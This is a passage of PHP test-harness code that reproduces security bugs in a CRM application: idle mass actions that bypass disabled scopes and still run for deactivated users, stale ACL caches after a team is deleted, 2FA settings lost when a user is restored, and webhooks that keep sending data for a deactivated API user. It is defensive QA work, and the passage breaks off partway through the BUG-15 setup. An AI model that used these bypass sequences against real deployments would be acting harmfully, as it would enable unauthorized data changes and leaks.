        'expected' => 'QueueUtil::removePendingJobDuplicates() keeps 1 untargeted overdue Pending job to execute '
            . 'and preserves future-scheduled, targeted (targetId!=null), and unrelated ScheduledJob Pending jobs '
            . '(overdue=1, future=1, targeted=1, unrelated=1).',
        'actual' => sprintf(
            'Inserted 2 untargeted overdue + 1 future + 1 targeted overdue Pending jobs for Cleanup (%s) '
            . '+ 1 unrelated (%s); after dedup: remainingOverdue=%d, remainingFuture=%d, '
            . 'remainingTargeted=%d, remainingUnrelated=%d.',
            $schedId,
            $otherSchedId,
            $remOverdue,
            $remFuture,
            $remTargeted,
            $remUnrelated,
        ),
        'evidence' => [
            'scheduledJobId' => $schedId,
            'otherScheduledJobId' => $otherSchedId,
            'overdueJobIds' => [$jOverdue1->getId(), $jOverdue2->getId()],
            'futureJobId' => $jFuture->getId(),
            'targetedJobId' => $jTargeted->getId(),
            'unrelatedJobId' => $jUnrelated->getId(),
            'remainingOverdue' => $remOverdue,
            'remainingFuture' => $remFuture,
            'remainingTargeted' => $remTargeted,
            'remainingUnrelated' => $remUnrelated,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-12 (JOB-03): Idle MassAction (idle=true) bypasses MassActionFactory::isDisabled()
 * (allowing tampering with disabled scopes like Note) AND executes queued mass actions for
 * deactivated users.
 *
 * @return array<string, mixed>
 */
function runBug12MassActionIdleBypassAndInactiveUser(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_12_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    // Sub-check A: Positive control (active user idle MassDelete succeeds on control Account)
    // followed by deactivated user still executing queued idle MassDelete on victim Account.
    $password = 'QaBug12Pass!123';
    $massUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug12_mass',
        $password,
        [
            Account::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_DELETE => Table::LEVEL_ALL,
            ],
        ],
    );
    $accControl = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG12 MassDelete Active Control']);
    $accVictim = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG12 MassDelete Victim']);

    $userApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug12_mass', $password);
    $userMassSvc = $userApp->getInjectableFactory()->create(MassActionService::class);

    $cronAppControl = new Application($applicationParams);
    $cronAppControl->setupSystemUser();

    // Positive control: active user's idle MassDelete MUST delete accControl.
    $maCtrlRes = $userMassSvc->process(
        Account::ENTITY_TYPE,
        'delete',
        MassActionServiceParams::create(
            MassActionParams::createWithIds(Account::ENTITY_TYPE, [$accControl->getId()])
        )->withIsIdle(true),
        (object) []
    );
    $maCtrlId = $maCtrlRes->getId();
    if ($maCtrlId === null || $maCtrlId === '') {
        throw new RuntimeException('BUG-12 control failed: idle MassDelete returned empty id.');
    }
    /** @var EntityManager $cronCtrlEm */
    $cronCtrlEm = $cronAppControl->getContainer()->getByClass(EntityManager::class);
    /** @var ?JobEntity $maCtrlJob */
    $maCtrlJob = $cronCtrlEm->getRDBRepositoryByClass(JobEntity::class)
        ->where([
            'className' => MassActionProcessJob::class,
            'targetId' => $maCtrlId,
            'targetType' => MassActionEntity::ENTITY_TYPE,
            'status' => JobStatus::PENDING,
        ])
        ->order('number', 'DESC')
        ->findOne();
    if ($maCtrlJob === null) {
        throw new RuntimeException("BUG-12 control failed: MassAction\\Service did not enqueue Pending job for {$maCtrlId}.");
    }
    $cronAppControl->getInjectableFactory()->create(JobRunner::class)->runThrowingException($maCtrlJob);
    /** @var ?JobEntity $maCtrlJobAfter */
    $maCtrlJobAfter = $cronCtrlEm->getRDBRepositoryByClass(JobEntity::class)->getById($maCtrlJob->getId());
    if ($maCtrlJobAfter === null || $maCtrlJobAfter->getStatus() !== JobStatus::SUCCESS) {
        throw new RuntimeException(sprintf(
            'BUG-12 control failed: control MassAction Job status=%s (expected Success).',
            $maCtrlJobAfter?->getStatus() ?? 'missing',
        ));
    }
    $ctrlAccDeleted = (int) $em->getSqlExecutor()
        ->execute("SELECT deleted FROM account WHERE id = '{$accControl->getId()}'")
        ->fetchColumn();
    if ($ctrlAccDeleted !== 1) {
        throw new RuntimeException(sprintf(
            'BUG-12 control failed: active user idle MassDelete did not delete control Account (deleted=%d).',
            $ctrlAccDeleted,
        ));
    }

    // Queue victim idle MassDelete while user is still active, then deactivate user via ORM.
    $maDelRes = $userMassSvc->process(
        Account::ENTITY_TYPE,
        'delete',
        MassActionServiceParams::create(
            MassActionParams::createWithIds(Account::ENTITY_TYPE, [$accVictim->getId()])
        )->withIsIdle(true),
        (object) []
    );
    $maDelId = $maDelRes->getId();
    if ($maDelId === null || $maDelId === '') {
        throw new RuntimeException('BUG-12 setup failed: idle MassDelete returned empty id.');
    }

    $massUser->set(User::FIELD_IS_ACTIVE, false);
    $em->saveEntity($massUser);

    // Boot a fresh cron Application AFTER deactivating $massUser so stale in-memory AclManager::$tableHashMap is never reused.
    $cronAppAfterDeactivate = new Application($applicationParams);
    $cronAppAfterDeactivate->setupSystemUser();

    /** @var EntityManager $cronDelEm */
    $cronDelEm = $cronAppAfterDeactivate->getContainer()->getByClass(EntityManager::class);
    /** @var ?JobEntity $maDelJob */
    $maDelJob = $cronDelEm->getRDBRepositoryByClass(JobEntity::class)
        ->where([
            'className' => MassActionProcessJob::class,
            'targetId' => $maDelId,
            'targetType' => MassActionEntity::ENTITY_TYPE,
            'status' => JobStatus::PENDING,
        ])
        ->order('number', 'DESC')
        ->findOne();
    if ($maDelJob === null) {
        throw new RuntimeException("BUG-12 setup failed: MassAction\\Service did not enqueue Pending job for {$maDelId}.");
    }

    $crashPattern = '/TypeError|ArgumentCountError|Undefined|Call to|SQLSTATE|PDOException|Fatal|ParseError|must be of type|Too few arguments|Cannot access|Cannot instantiate|Class .* not found|Division by zero|Allowed memory size/i';
    $domainRejectionPattern = '/\binactive\b|\bdeactivat|\bnot\s+active\b|\b(?:user|mass\s+action|action)(?:\s+[\'"\w]+)?\s+is\s+disabled\b|\bdisabled\s+for\b|\bforbidden\b|\bnot\s+allowed\b|\bno\s+access\b|\baccess\s+denied\b/i';

    $delJobErr = '';
    $delJobRun = reproRunJobCapturingLoggedException($cronAppAfterDeactivate, $maDelJob);
    $delEx = $delJobRun['rethrown'];
    $delLogged = $delJobRun['logged'];
    $delInner = $delJobRun['inner'];
    if ($delEx instanceof Forbidden) {
        $delJobErr = get_class($delEx) . ': ' . $delEx->getMessage();
    } elseif ($delEx instanceof RuntimeException) {
        // MassAction\Jobs\Process wraps exceptions into RuntimeException("Mass action job error: ...").
        // First, unconditionally rethrow unexpected PHP/DB crash signatures so broken fixes surface as ERROR.
        if (preg_match($crashPattern, $delEx->getMessage()) === 1) {
            throw $delEx;
        }
        $delIsDomainRejection = $delInner !== null
            ? reproExceptionChainHasForbidden($delInner)
            : (reproExceptionChainHasForbidden($delLogged) || preg_match($domainRejectionPattern, $delEx->getMessage()) === 1);
        if ($delIsDomainRejection) {
            $delJobErr = get_class($delEx) . ': ' . $delEx->getMessage();
        } else {
            throw $delEx;
        }
    } elseif ($delEx instanceof Throwable) {
        throw $delEx;
    }

    $expectedDelJobStatus = $delJobErr !== ''
        ? JobStatus::FAILED
        : JobStatus::SUCCESS;
    /** @var ?JobEntity $maDelJobAfter */
    $maDelJobAfter = $cronDelEm->getRDBRepositoryByClass(JobEntity::class)->getById($maDelJob->getId());
    if ($maDelJobAfter === null || $maDelJobAfter->getStatus() !== $expectedDelJobStatus) {
        throw new RuntimeException(sprintf(
            'BUG-12 Sub-check A failed: MassAction Job %s status=%s (expected %s).',
            $maDelJob->getId(),
            $maDelJobAfter?->getStatus() ?? 'missing',
            $expectedDelJobStatus,
        ));
    }

    $delMassActionStatusRaw = $em->getSqlExecutor()
        ->execute("SELECT status FROM mass_action WHERE id = '{$maDelId}'")
        ->fetchColumn();
    $delMassActionStatus = is_string($delMassActionStatusRaw) ? $delMassActionStatusRaw : 'missing';

    $accDeleted = (int) $em->getSqlExecutor()
        ->execute("SELECT deleted FROM account WHERE id = '{$accVictim->getId()}'")
        ->fetchColumn();
    $inactiveUserBypassed = $accDeleted === 1;

    // Sub-check B: Sync Note mass update throws Forbidden (control), idle=true bypasses isDisabled().
    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    $adminMassSvc = $adminApp->getInjectableFactory()->create(MassActionService::class);
    $noteVictim = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_UPDATE,
        'post' => 'BUG12_ORIGINAL_AUDIT_NOTE',
    ]);

    $syncBlocked = false;
    try {
        $adminMassSvc->process(
            Note::ENTITY_TYPE,
            'update',
            MassActionServiceParams::create(
                MassActionParams::createWithIds(Note::ENTITY_TYPE, [$noteVictim->getId()])
            )->withIsIdle(false),
            (object) ['post' => 'BUG12_SYNC_TAMPER']
        );
    } catch (Forbidden) {
        $syncBlocked = true;
    }

    $idleErr = '';
    $idleNoteId = null;
    $idleBlockedAtSchedule = false;
    $idleMassActionStatus = null;
    try {
        $idleNoteRes = $adminMassSvc->process(
            Note::ENTITY_TYPE,
            'update',
            MassActionServiceParams::create(
                MassActionParams::createWithIds(Note::ENTITY_TYPE, [$noteVictim->getId()])
            )->withIsIdle(true),
            (object) ['post' => 'BUG12_IDLE_TAMPER']
        );
        $idleNoteId = $idleNoteRes->getId();
    } catch (Forbidden $e) {
        $idleBlockedAtSchedule = true;
        $idleErr = get_class($e) . ': ' . $e->getMessage();
    }

    if (!$idleBlockedAtSchedule) {
        if ($idleNoteId === null || $idleNoteId === '') {
            throw new RuntimeException(
                'BUG-12 check failed: idle Note mass update returned empty id without throwing Forbidden.'
            );
        }

        // Boot a fresh cron Application for Sub-check B to isolate AclManager state from Sub-check A.
        $cronAppSubB = new Application($applicationParams);
        $cronAppSubB->setupSystemUser();

        /** @var EntityManager $cronSubBEm */
        $cronSubBEm = $cronAppSubB->getContainer()->getByClass(EntityManager::class);
        /** @var ?JobEntity $idleNoteJob */
        $idleNoteJob = $cronSubBEm->getRDBRepositoryByClass(JobEntity::class)
            ->where([
                'className' => MassActionProcessJob::class,
                'targetId' => $idleNoteId,
                'targetType' => MassActionEntity::ENTITY_TYPE,
                'status' => JobStatus::PENDING,
            ])
            ->order('number', 'DESC')
            ->findOne();
        if ($idleNoteJob === null) {
            throw new RuntimeException(
                "BUG-12 setup failed: MassAction\\Service did not enqueue Pending job for idle Note mass update {$idleNoteId}."
            );
        }

        $idleJobRun = reproRunJobCapturingLoggedException($cronAppSubB, $idleNoteJob);
        $idleEx = $idleJobRun['rethrown'];
        $idleLogged = $idleJobRun['logged'];
        $idleInner = $idleJobRun['inner'];
        if ($idleEx instanceof Forbidden) {
            $idleErr = get_class($idleEx) . ': ' . $idleEx->getMessage();
        } elseif ($idleEx instanceof RuntimeException) {
            if (preg_match($crashPattern, $idleEx->getMessage()) === 1) {
                throw $idleEx;
            }
            $idleIsDomainRejection = $idleInner !== null
                ? reproExceptionChainHasForbidden($idleInner)
                : (reproExceptionChainHasForbidden($idleLogged) || preg_match($domainRejectionPattern, $idleEx->getMessage()) === 1);
            if ($idleIsDomainRejection) {
                $idleErr = get_class($idleEx) . ': ' . $idleEx->getMessage();
            } else {
                throw $idleEx;
            }
        } elseif ($idleEx instanceof Throwable) {
            throw $idleEx;
        }

        $expectedIdleJobStatus = $idleErr !== ''
            ? JobStatus::FAILED
            : JobStatus::SUCCESS;
        /** @var ?JobEntity $idleNoteJobAfter */
        $idleNoteJobAfter = $cronSubBEm->getRDBRepositoryByClass(JobEntity::class)->getById($idleNoteJob->getId());
        if ($idleNoteJobAfter === null || $idleNoteJobAfter->getStatus() !== $expectedIdleJobStatus) {
            throw new RuntimeException(sprintf(
                'BUG-12 Sub-check B failed: MassAction Job %s status=%s (expected %s).',
                $idleNoteJob->getId(),
                $idleNoteJobAfter?->getStatus() ?? 'missing',
                $expectedIdleJobStatus,
            ));
        }

        $idleMassActionStatusRaw = $em->getSqlExecutor()
            ->execute("SELECT status FROM mass_action WHERE id = '{$idleNoteId}'")
            ->fetchColumn();
        $idleMassActionStatus = is_string($idleMassActionStatusRaw) ? $idleMassActionStatusRaw : 'missing';
    }

    $notePostAfter = (string) $em->getSqlExecutor()
        ->execute("SELECT post FROM note WHERE id = '{$noteVictim->getId()}'")
        ->fetchColumn();
    $disabledBypassed = $notePostAfter === 'BUG12_IDLE_TAMPER';

    $subAExplicitlyRejected = $delJobErr !== ''
        && $delMassActionStatus === MassActionEntity::STATUS_FAILED;
    $subBExplicitlyRejected = $idleBlockedAtSchedule
        || ($idleErr !== '' && $idleMassActionStatus === MassActionEntity::STATUS_FAILED);

    if (!$syncBlocked) {
        $status = 'ERROR';
    } elseif ($inactiveUserBypassed || $disabledBypassed) {
        $status = 'REPRODUCED';
    } elseif (
        $notePostAfter === 'BUG12_ORIGINAL_AUDIT_NOTE'
        && $subAExplicitlyRejected
        && $subBExplicitlyRejected
    ) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_12_ID,
        'status' => $status,
        'expected' => 'Idle MassAction enforces isDisabled() (blocking Note update at schedule or failing job '
            . 'with status=Failed while preserving note.post=BUG12_ORIGINAL_AUDIT_NOTE) and refuses execution '
            . 'when the scheduling user is deactivated (explicit error + mass_action.status=Failed).',
        'actual' => sprintf(
            'activeControlAccountDeleted=YES, deactivatedUserDeletedAccount=%s (status=%s, err=%s); '
            . 'syncNoteBlocked=%s, idleBlockedAtSchedule=%s, idleStatus=%s, idleNotePostAfter=%s (err=%s).',
            $inactiveUserBypassed ? 'YES (BUG)' : 'NO',
            $delMassActionStatus,
            $delJobErr !== '' ? $delJobErr : 'none',
            $syncBlocked ? 'YES' : 'NO',
            $idleBlockedAtSchedule ? 'YES' : 'NO',
            $idleMassActionStatus ?? 'n/a',
            $notePostAfter,
            $idleErr !== '' ? $idleErr : 'none',
        ),
        'evidence' => [
            'activeControlAccountDeleted' => true,
            'inactiveUserBypassed' => $inactiveUserBypassed,
            'disabledActionBypassed' => $disabledBypassed,
            'syncControlBlocked' => $syncBlocked,
            'delMassActionId' => $maDelId,
            'delMassActionStatus' => $delMassActionStatus,
            'subAExplicitlyRejected' => $subAExplicitlyRejected,
            'idleBlockedAtSchedule' => $idleBlockedAtSchedule,
            'idleMassActionId' => $idleNoteId,
            'idleMassActionStatus' => $idleMassActionStatus,
            'subBExplicitlyRejected' => $subBExplicitlyRejected,
            'notePostAfter' => $notePostAfter,
            'delJobErr' => $delJobErr,
            'idleErr' => $idleErr,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-13 (RESTORE-01): Soft-deleting a Team never invalidates per-user disk ACL cache
 * (`data/cache/application/acl/{userId}.php`) and never clears `user.default_team_id`.
 *
 * @return array<string, mixed>
 */
function runBug13TeamDeleteRestoreStaleAclCache(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_13_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    /** @var ServiceContainer $adminSc */
    $adminSc = $adminApp->getContainer()->getByClass(ServiceContainer::class);

    $role = $em->getNewEntity(Role::ENTITY_TYPE);
    $role->setMultiple([
        'name' => 'bug13_team_only_role',
        Role::FIELD_DATA => json_decode(
            json_encode([
                Account::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                ],
            ], JSON_THROW_ON_ERROR),
            false,
            512,
            JSON_THROW_ON_ERROR
        ),
    ]);
    $em->saveEntity($role);

    $team = $adminSc->getByClass(Team::class)->create((object) [
        'name' => 'BUG13 Privileged Team',
        'rolesIds' => [$role->getId()],
    ], CreateParams::create())->getEntity();
    $teamId = $team->getId();

    $password = 'QaBug13Pass!123';
    $member = $em->getNewEntity(User::ENTITY_TYPE);
    $member->setMultiple([
        User::FIELD_USER_NAME => 'repro_bug13_member',
        'firstName' => 'QA',
        'lastName' => 'Bug13Member',
        User::FIELD_PASSWORD => (new PasswordHash($config))->hash($password),
        User::FIELD_TYPE => User::TYPE_REGULAR,
        User::FIELD_IS_ACTIVE => true,
        'teamsIds' => [$teamId],
        'defaultTeamId' => $teamId,
    ]);
    $em->saveEntity($member);

    $targetAcc = $em->createEntity(Account::ENTITY_TYPE, ['name' => 'BUG13 Protected Account']);

    // Control: member can read Account via Team role (populates disk ACL cache).
    $useCacheEnabled = (bool) $config->get('useCache');
    $uAppBefore = reproBootAuthenticatedApp($applicationParams, 'repro_bug13_member', $password);
    $readBeforeOk = $uAppBefore->getContainer()->getByClass(ServiceContainer::class)
        ->getByClass(Account::class)
        ->read($targetAcc->getId(), ReadParams::create())
        ->getEntity()
        ->getId() === $targetAcc->getId();

    $aclCacheFile = 'data/cache/application/acl/' . $member->getId() . '.php';
    $aclCachePopulated = is_file($aclCacheFile);

    // Admin soft-deletes Team.
    $adminSc->getByClass(Team::class)->delete($teamId, DeleteParams::create());

    $defaultTeamAfter = $em->getSqlExecutor()
        ->execute("SELECT default_team_id FROM `user` WHERE id = '{$member->getId()}'")
        ->fetchColumn();
    $defaultTeamDangling = $defaultTeamAfter === $teamId;

    // Fresh request as member AFTER Team soft-delete (on fixed delete, this populates denied ACL cache).
    $uAppAfter = reproBootAuthenticatedApp($applicationParams, 'repro_bug13_member', $password);
    $stillReadsAfterDelete = false;
    try {
        $uAppAfter->getContainer()->getByClass(ServiceContainer::class)
            ->getByClass(Account::class)
            ->read($targetAcc->getId(), ReadParams::create());
        $stillReadsAfterDelete = true;
    } catch (Forbidden) {
        $stillReadsAfterDelete = false;
    }

    // Admin restores soft-deleted Team; verify member immediately regains Account read access
    // (catches partial delete-only fixes that forget to clear stale post-delete Forbidden ACL cache on restore).
    $adminSc->getByClass(Team::class)->restoreDeleted($teamId);
    $uAppAfterRestore = reproBootAuthenticatedApp($applicationParams, 'repro_bug13_member', $password);
    $readsAfterRestore = false;
    try {
        $readsAfterRestore = $uAppAfterRestore->getContainer()->getByClass(ServiceContainer::class)
            ->getByClass(Account::class)
            ->read($targetAcc->getId(), ReadParams::create())
            ->getEntity()
            ->getId() === $targetAcc->getId();
    } catch (Forbidden) {
        $readsAfterRestore = false;
    }

    if (!$readBeforeOk || !$useCacheEnabled || !$aclCachePopulated) {
        $status = 'ERROR';
    } elseif ($stillReadsAfterDelete || $defaultTeamDangling || !$readsAfterRestore) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_13_ID,
        'status' => $status,
        'expected' => 'Deleting a Team immediately invalidates member ACL cache (Account read -> 403) '
            . 'and clears user.default_team_id; restoring the Team invalidates stale denied ACL cache so member regains read access.',
        'actual' => sprintf(
            'useCache=%s, aclCachePopulated=%s, readBeforeDelete=%s; after Team %s soft-delete: '
            . 'memberStillReads=%s, defaultTeamDangling=%s; after restoreDeleted: memberReadsAfterRestore=%s.',
            $useCacheEnabled ? 'true' : 'false',
            $aclCachePopulated ? 'YES' : 'NO',
            $readBeforeOk ? 'YES' : 'NO',
            $teamId,
            $stillReadsAfterDelete ? 'YES (BUG)' : 'NO',
            $defaultTeamDangling ? 'YES (BUG)' : 'NO',
            $readsAfterRestore ? 'YES' : 'NO (STALE CACHE)',
        ),
        'evidence' => [
            'teamId' => $teamId,
            'memberUserId' => $member->getId(),
            'targetAccountId' => $targetAcc->getId(),
            'useCacheEnabled' => $useCacheEnabled,
            'aclCachePopulated' => $aclCachePopulated,
            'readBeforeDelete' => $readBeforeOk,
            'stillReadsAfterTeamDelete' => $stillReadsAfterDelete,
            'defaultTeamIdAfterDelete' => is_string($defaultTeamAfter) ? $defaultTeamAfter : null,
            'defaultTeamDangling' => $defaultTeamDangling,
            'readsAfterTeamRestore' => $readsAfterRestore,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-14 (RESTORE-03): Soft-deleting and restoring a User leaves UserData (TOTP 2FA config)
 * deleted and silently auto-creates a blank UserData row with auth2FA=false.
 *
 * @return array<string, mixed>
 */
function runBug14UserDeleteRestore2faWiped(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_14_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    /** @var ServiceContainer $adminSc */
    $adminSc = $adminApp->getContainer()->getByClass(ServiceContainer::class);

    $user = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug14_2fa',
        'QaBug14Pass!123',
        [Account::ENTITY_TYPE => [Table::ACTION_READ => Table::LEVEL_ALL]],
    );
    $userId = $user->getId();

    $origTotpSecret = 'JBSWY3DPEHPK3PXP';
    /** @var \Espo\Repositories\UserData $udRepo */
    $udRepo = $em->getRDBRepositoryByClass(UserData::class);
    $userData = $udRepo->getByUserId($userId);
    if ($userData === null) {
        throw new RuntimeException("BUG-14 setup failed: UserData not returned for user '{$userId}'.");
    }
    $userData->set([
        'auth2FA' => true,
        'auth2FAMethod' => 'Totp',
        'auth2FATotpSecret' => $origTotpSecret,
    ]);
    $em->saveEntity($userData);
    $origUdId = $userData->getId();

    // Positive control: confirm 2FA fields persisted before deleting User.
    $udBeforeDelete = $udRepo->getByUserId($userId);
    if (
        $udBeforeDelete === null ||
        !(bool) $udBeforeDelete->get('auth2FA') ||
        $udBeforeDelete->get('auth2FAMethod') !== 'Totp' ||
        $udBeforeDelete->get('auth2FATotpSecret') !== $origTotpSecret
    ) {
        throw new RuntimeException("BUG-14 setup failed: 2FA configuration did not persist for user '{$userId}'.");
    }

    $adminSc->getByClass(User::class)->delete($userId, DeleteParams::create());
    $origUdDeletedOnDelete = (int) $em->getSqlExecutor()
        ->execute("SELECT deleted FROM user_data WHERE id = '{$origUdId}'")
        ->fetchColumn();

    $adminSc->getByClass(User::class)->restoreDeleted($userId);

    $freshApp = new Application($applicationParams);
    $freshApp->setupSystemUser();
    /** @var EntityManager $freshEm */
    $freshEm = $freshApp->getContainer()->getByClass(EntityManager::class);
    /** @var \Espo\Repositories\UserData $freshUdRepo */
    $freshUdRepo = $freshEm->getRDBRepositoryByClass(UserData::class);
    $udAfterRestore = $freshUdRepo->getByUserId($userId);
    if ($udAfterRestore === null) {
        throw new RuntimeException("BUG-14 check failed: UserData not returned after restore for user '{$userId}'.");
    }

    $auth2FaAfter = (bool) $udAfterRestore->get('auth2FA');
    $methodAfter = $udAfterRestore->get('auth2FAMethod');
    $secretAfter = $udAfterRestore->get('auth2FATotpSecret');
    $totalUdRows = (int) $freshEm->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM user_data WHERE user_id = '{$userId}'")
        ->fetchColumn();
    $activeUdRows = (int) $freshEm->getSqlExecutor()
        ->execute("SELECT COUNT(*) FROM user_data WHERE user_id = '{$userId}' AND deleted = 0")
        ->fetchColumn();

    if (!$auth2FaAfter || $methodAfter !== 'Totp' || $secretAfter !== $origTotpSecret) {
        $status = 'REPRODUCED';
    } elseif ($activeUdRows === 1) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_14_ID,
        'status' => $status,
        'expected' => 'Restoring a soft-deleted User also restores their UserData so auth2FA=true, '
            . 'auth2FAMethod=Totp, and auth2FATotpSecret remain intact (with 1 active user_data row).',
        'actual' => sprintf(
            'After delete+restore of User %s: origUserDataDeletedOnDelete=%d, auth2FaAfter=%s, '
            . 'methodAfter=%s, secretPreserved=%s, userDataRows(total=%d, active=%d).',
            $userId,
            $origUdDeletedOnDelete,
            $auth2FaAfter ? 'true' : 'false',
            is_string($methodAfter) ? $methodAfter : 'null',
            $secretAfter === $origTotpSecret ? 'YES' : 'NO',
            $totalUdRows,
            $activeUdRows,
        ),
        'evidence' => [
            'userId' => $userId,
            'origUserDataId' => $origUdId,
            'origUdDeletedOnDelete' => $origUdDeletedOnDelete === 1,
            'auth2FaAfterRestore' => $auth2FaAfter,
            'auth2FaMethodAfterRestore' => is_string($methodAfter) ? $methodAfter : null,
            'secretPreserved' => $secretAfter === $origTotpSecret,
            'totalUserDataRows' => $totalUdRows,
            'activeUserDataRows' => $activeUdRows,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-15: Webhook\Queue::processSendingGroup() skips $user->isActive() check, allowing
 * a deactivated API User's webhook to continue exfiltrating CRM records.
 *
 * Positive control: active API User with Account read=all delivers secret Account A.
 * Negative check: after deactivating the API User and clearing ACL cache, a fresh cron
 * Application still delivers secret Account B instead of dropping the queue item.
 *
 * @return array<string, mixed>
 */
function runBug15WebhookDeactivatedApiUserExfil(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_15_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $role = $em->createEntity(Role::ENTITY_TYPE, [
        'name' => 'repro_bug15_api_role',
        'data' => (object) [
            Account::ENTITY_TYPE => (object) [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
    ]);

    /** @var User $apiUser */
    $apiUser = $em->createEntity(User::ENTITY_TYPE, [
        'userName' => 'repro_bug15_api_user',
        'lastName' => 'Bug15Api',
        'type' => User::TYPE_API,
        'authMethod' => 'ApiKey',
        'isActive' => true,
        'rolesIds' => [$role->getId()],
    ]);
    $apiUserId = $apiUser->getId();

    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    /** @var ServiceContainer $adminServices */
    $adminServices = $adminApp->getContainer()->get('recordServiceContainer');
    $webhookSvc = $adminServices->get(Webhook::ENTITY_TYPE);

    $webhook = $webhookSvc->create((object) [
        'event' => 'Account.create',
        'url' => 'https://93.184.216.34/repro-bug15-hook',
        'userId' => $apiUserId,
        'isActive' => true,
    ], CreateParams::create());
    $webhookId = $webhook->getId();

    $runQueueForFreshCron = static function (int $httpStatus = 200) use ($applicationParams, $webhookId): array {
        $cronApp = new Application($applicationParams);
        $cronApp->setupSystemUser();

        $recordingSender = new class ($httpStatus) extends WebhookSender {
            /** @var list<array{webhookId: string, payloadJson: string}> */
            public array $deliveries = [];

            public function __construct(
                private int $httpStatus,
            ) {}

            /**
             * @param array<int, mixed> $dataList
             */
            public function send(Webhook $webhook, array $dataList): int
            {
                $this->deliveries[] = [
                    'webhookId' => $webhook->getId(),
                    'payloadJson' => (string) json_encode($dataList),
                ];

                return $this->httpStatus;
            }
        };

        /** @var WebhookQueue $queue */
        $queue = $cronApp->getInjectableFactory()->createWith(WebhookQueue::class, [
            'sender' => $recordingSender,
        ]);
        $queue->process();

        $matched = [];
        foreach ($recordingSender->deliveries as $delivery) {
            if ($delivery['webhookId'] === $webhookId) {
                $matched[] = $delivery;
            }
        }

        return $matched;
    };

    $pdo = $em->getPDO();
    $fetchQueueStatus = static function (string $targetId) use ($pdo, $webhookId): string {
        $stmt = $pdo->prepare(
            'SELECT status FROM webhook_queue_item WHERE webhook_id = ?'
            . ' AND target_id = ? AND deleted = 0 ORDER BY number DESC LIMIT 1'
        );
        $stmt->execute([$webhookId, $targetId]);
        $queueRow = $stmt->fetch(\PDO::FETCH_ASSOC);

        return is_array($queueRow) && isset($queueRow['status']) ? (string) $queueRow['status'] : 'deleted';
    };

    try {
        // Positive control: active API user creates Account A -> webhook delivers payload.
        $controlAccountName = 'BUG15_CONTROL_ACTIVE_API_ACCOUNT';
        $adminServices->get(Account::ENTITY_TYPE)->create((object) [
            'name' => $controlAccountName,
        ], CreateParams::create());

        $controlDeliveries = $runQueueForFreshCron(200);
        $controlDelivered = false;
        foreach ($controlDeliveries as $d) {
            if (str_contains($d['payloadJson'], $controlAccountName)) {
                $controlDelivered = true;
            }
        }

        // Pre-queue a secret Account into webhook_queue_item (status=Pending) BEFORE deactivating the API user:
        // running WebhookQueue::process() with transient HTTP 503 drains WebhookEventQueueItem into a real
        // webhook_queue_item row and schedules retry (status remains Pending); clearing process_at makes it
        // immediately eligible on the post-deactivation cron run (catches fixes that only guard processEvents).
        $preQueuedSecretName = 'BUG15_SECRET_PREQUEUED_BEFORE_DEACTIVATE';
        $preQueuedAccount = $adminServices->get(Account::ENTITY_TYPE)->create((object) [
            'name' => $preQueuedSecretName,
        ], CreateParams::create())->getEntity();

        $runQueueForFreshCron(503);
        $stmtClearProcessAt = $pdo->prepare(
            'UPDATE webhook_queue_item SET process_at = NULL WHERE webhook_id = ? AND target_id = ? AND deleted = 0'
        );
        $stmtClearProcessAt->execute([$webhookId, $preQueuedAccount->getId()]);
        $preQueuedBeforeDeactivateStatus = $fetchQueueStatus($preQueuedAccount->getId());

        // Deactivate API user and clear ACL cache, then create post-deactivation secret Account B.
        /** @var ?User $apiUserLoaded */
        $apiUserLoaded = $em->getRDBRepositoryByClass(User::class)->getById($apiUserId);
        if ($apiUserLoaded === null) {
            throw new RuntimeException("BUG-15 setup failed: API user {$apiUserId} not found.");
        }
        $apiUserLoaded->set(User::FIELD_IS_ACTIVE, false);
        $em->saveEntity($apiUserLoaded);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($apiUserLoaded);

        $secretAccountName = 'BUG15_SECRET_AFTER_DEACTIVATE_ACCOUNT';
        $secretAccount = $adminServices->get(Account::ENTITY_TYPE)->create((object) [
            'name' => $secretAccountName,
